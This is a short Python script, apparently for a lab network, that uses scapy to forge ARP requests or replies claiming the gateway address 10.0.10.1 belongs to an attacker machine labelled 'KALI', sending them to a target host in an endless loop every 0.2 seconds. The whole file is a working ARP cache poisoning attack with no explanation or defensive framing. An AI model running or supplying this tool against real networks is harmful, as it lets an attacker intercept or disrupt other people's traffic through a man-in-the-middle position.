import sys, time
from scapy.all import ARP, Ether, sendp
KALI = "00:50:56:00:10:66"; PC1 = "00:50:79:66:68:00"
op = 1 if sys.argv[1] == "request" else 2
pkt = Ether(src=KALI, dst=PC1) / ARP(op=op, hwsrc=KALI, psrc="10.0.10.1",
                                     hwdst=PC1 if op == 2 else "00:00:00:00:00:00", pdst="10.0.10.11")
while True:
    sendp(pkt, iface="eth0", verbose=False)
    time.sleep(0.2)
